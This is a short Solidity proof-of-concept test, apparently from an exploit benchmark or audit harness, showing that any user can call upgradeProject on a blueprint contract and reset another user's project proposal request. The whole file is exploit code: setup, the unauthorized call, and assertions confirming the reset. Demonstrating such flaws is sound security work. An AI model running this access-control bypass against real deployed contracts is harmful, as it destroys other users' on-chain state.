// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_348_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = makeAddr("victim");
        bytes32 pid = bytes32(uint256(0x1234));

        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server.example");

        (, bytes32 reqBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(reqBefore != bytes32(0), "setup failed: no proposal request");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("upgradeProject_anyUser", address(blueprint), data);
        assertTrue(ok, "bypass failed: upgradeProject not callable by arbitrary user");

        (, bytes32 reqAfter,) = blueprint.getProjectInfo(pid);
        assertEq(reqAfter, bytes32(0), "project state was not reset by attacker");

        _impact("token_decimals", 18);
    }
}
